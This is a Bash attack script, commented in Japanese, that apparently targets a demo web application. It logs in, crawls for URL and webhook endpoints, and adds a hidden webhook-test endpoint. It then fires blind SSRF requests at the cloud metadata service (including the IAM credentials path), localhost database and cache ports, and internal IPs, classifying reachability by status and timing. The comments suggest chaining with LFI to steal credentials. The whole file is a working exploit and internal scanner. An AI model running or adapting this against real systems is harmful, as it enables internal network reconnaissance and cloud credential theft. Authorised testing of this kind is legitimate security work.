#!/bin/bash
# SSRF: URLを受け取るエンドポイントを発見して内部ネットワークをスキャン

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-hanako.tanaka@email.demo.nrkk.technology:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== SSRF ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# Step1: クロールしてURLを受け取りそうなエンドポイントを発見
log "Step1: サイトをクロールしてURL/Webhook系エンドポイントを発見..."
if [ ! -f "$DISCOVERED_URLS" ]; then
    crawl_site
fi

# URL・Webhook系のURLを抽出
SSRF_ENDPOINTS=()
WEBHOOK_PATHS=$(find_urls_matching "(webhook|callback|url|fetch|proxy|ping|notify|hook|import)")
for path in $WEBHOOK_PATHS; do
    ok "Webhook/URL系URL発見: $path"
    SSRF_ENDPOINTS+=("$path")
done

WEBHOOK_FORMS=$(find_forms_matching "(webhook|callback|import|fetch|url|proxy)")
for action in $WEBHOOK_FORMS; do
    ok "Webhook/URL系フォーム発見: $action"
    SSRF_ENDPOINTS+=("$action")
done
sleep_delay

# Step2: フォームにurl/webhook系の入力フィールドがないか探す
log "Step2: ページ内のURL入力フィールドを探索..."
while IFS= read -r path; do
    BODY=$(get "$path")
    # type=url または name に url/webhook を含む input を探す
    URL_INPUTS=$(echo "$BODY" | grep -oiP "<input[^>]+(type=[\"']?url[\"']?|name=[\"']?[^\"']*url[^\"']*[\"']|name=[\"']?[^\"']*webhook[^\"']*[\"'])[^>]*>" | head -3)
    if [ -n "$URL_INPUTS" ]; then
        ok "URL入力フィールドあり: $path"
        SSRF_ENDPOINTS+=("$path")
    fi
    sleep 0.1
done < <(head -40 "$DISCOVERED_URLS" 2>/dev/null)
sleep_delay

# webhook-test はチャット画面のどこからもリンクされておらず<form>も存在しない
# （JS/フォーム両方のクロールでは絶対に見つからない、API専用のエンドポイント）。
# クロールでの発見有無に関わらず、既知の正規の呼び先として常に追加する。
# （クロールが無関係なフォーム——例えば /contacts/import 等——を誤って
#  webhook系と判定しても、本来の標的がマスクされて試されずじまいにならないようにする）
log "Webhook系エンドポイントを直接探索（UIリンクが存在しないため直接探索が本筋）..."
CHAT_BODY=$(get "/chat")
GROUP_IDS=$(echo "$CHAT_BODY" | grep -oP '/chat/groups/\K\d+' | sort -u | head -3)
for gid in $GROUP_IDS; do
    SSRF_ENDPOINTS+=("/chat/groups/$gid/webhook-test")
    ok "Webhookエンドポイント候補: /chat/groups/$gid/webhook-test"
done
# グループがなければ作成（webhook-test は {id} の実在チェックをしないため、
# 実はグループを持たなくても適当なIDで試せるが、自然な動線として一応作っておく）
if [ -z "$GROUP_IDS" ]; then
    warn "チャットグループなし。作成を試みる..."
    CSRF=$(get_csrf "/chat/groups/create")
    curl -s -o /dev/null \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL/chat/groups" \
        -d "_token=${CSRF}&name=test"
    CHAT_BODY=$(get "/chat")
    GID=$(echo "$CHAT_BODY" | grep -oP '/chat/groups/\K\d+' | head -1)
    [ -n "$GID" ] && SSRF_ENDPOINTS+=("/chat/groups/$GID/webhook-test")
fi
sleep_delay

# Step3: 発見したエンドポイントにSSRFを試行
#
# このエンドポイント（testWebhook）はレスポンスに {"status":.., "duration_ms":..} しか
# 返さない。取得先の本文（AMI IDやクレデンシャル等）は一切エコーされないため、
# 「本文にそれらしき文字列が含まれるか」では絶対に成功判定できない（ブラインドSSRF）。
# 実際に攻撃者が得られる・使える情報は次の2つだけ:
#   - status: 200 なら相手がHTTPで応答している（＝到達可能・生きている）
#   - duration_ms: 即時失敗(数十〜数百ms)は「接続拒否 or 非HTTPプロトコルで応答」、
#                  タイムアウト間際(5000ms近辺)は「フィルタされている/ホストが存在しない」
# という「到達可能性ベースの内部ポートスキャン」が実際の効果であり、それをそのまま出力する。
ssrf_request() {
    local endpoint="$1" url="$2"
    # POST JSON
    curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL$endpoint" \
        -H "Content-Type: application/json" \
        -d "{\"url\": \"$url\"}" --max-time 8 2>/dev/null
}

SSRF_TARGETS=(
    "http://169.254.169.254/latest/meta-data/"
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
    "http://localhost:80"
    "http://localhost:3306"
    "http://localhost:6379"
    "http://localhost:9200"
    "http://127.0.0.1:22"
    "http://172.17.0.1/"
    "http://10.0.0.1/"
)

# {"status":N,"duration_ms":N} から該当可能性を分類する（本文は読めない前提のブラインド判定）。
classify_ssrf_result() {
    local target="$1" resp="$2"
    python3 - "$target" "$resp" <<'PYEOF'
import json, sys
target, resp = sys.argv[1], sys.argv[2]
try:
    data = json.loads(resp)
    status = int(data.get("status", 0))
    duration = int(data.get("duration_ms", 0))
except Exception:
    print(f"PARSE_ERROR|{target}|レスポンス解析失敗（リクエスト自体が届いていない可能性）")
    sys.exit(0)

is_metadata = "169.254.169.254" in target
if status == 200:
    tag = "CRITICAL" if is_metadata else "OPEN"
    print(f"{tag}|{target}|到達可能・HTTPで200応答 ({duration}ms)")
elif status != 0:
    print(f"OPEN|{target}|到達可能・HTTPで応答 (status={status}, {duration}ms)")
elif duration >= 4500:
    print(f"FILTERED|{target}|応答なし・タイムアウト間際 ({duration}ms) → フィルタ/ホスト不在の可能性")
else:
    print(f"CLOSED_OR_NONHTTP|{target}|即時失敗 ({duration}ms) → 接続拒否、または非HTTPプロトコルで応答(ポート自体は開いている可能性)")
PYEOF
}

RESULTS_FILE="/tmp/ssrf_scan_results.txt"
> "$RESULTS_FILE"

for endpoint in $(printf '%s\n' "${SSRF_ENDPOINTS[@]}" | sort -u | head -5); do
    log "SSRFターゲット（経由エンドポイント）: $endpoint"
    for target in "${SSRF_TARGETS[@]}"; do
        RESP=$(ssrf_request "$endpoint" "$target")
        RESULT=$(classify_ssrf_result "$target" "$RESP")
        echo "$RESULT" >> "$RESULTS_FILE"
        TAG=$(echo "$RESULT" | cut -d'|' -f1)
        MSG=$(echo "$RESULT" | cut -d'|' -f3-)
        case "$TAG" in
            CRITICAL) ok "!!! CRITICAL: $target → $MSG !!!" ;;
            OPEN)      ok "$target → $MSG" ;;
            *)         warn "$target → $MSG" ;;
        esac
        sleep 0.3
    done
    sleep_delay
done

# Step4: 偵察結果のサマリ（到達可能なホスト/ポートの一覧＝次の攻撃対象の地図）
# grep の `|` の扱いは実装依存（BRE/ERE/PCRE）でブレるため、集計は awk で行う。
log "Step4: ブラインドSSRFによる内部到達性マップ..."
OPEN_COUNT=$(awk -F'|' '$1=="OPEN"||$1=="CRITICAL"' "$RESULTS_FILE" 2>/dev/null | wc -l | tr -d ' ')
HAS_CRITICAL=$(awk -F'|' '$1=="CRITICAL"' "$RESULTS_FILE" 2>/dev/null | wc -l | tr -d ' ')
if [ "${HAS_CRITICAL:-0}" -gt 0 ]; then
    ok "!!! AWS/クラウドメタデータサービス(169.254.169.254)に到達可能 !!!"
    warn "本文は読めないため今回は直接の認証情報奪取はできないが、到達可能という事実自体が"
    warn "重大な所見（本文を読める別の脆弱性[LFI等]と組み合わせれば実際にクレデンシャルを奪取できる経路がある）"
fi
ok "到達可能と判定したターゲット: ${OPEN_COUNT:-0} 件（詳細は $RESULTS_FILE）"

log "SSRF 攻撃完了"
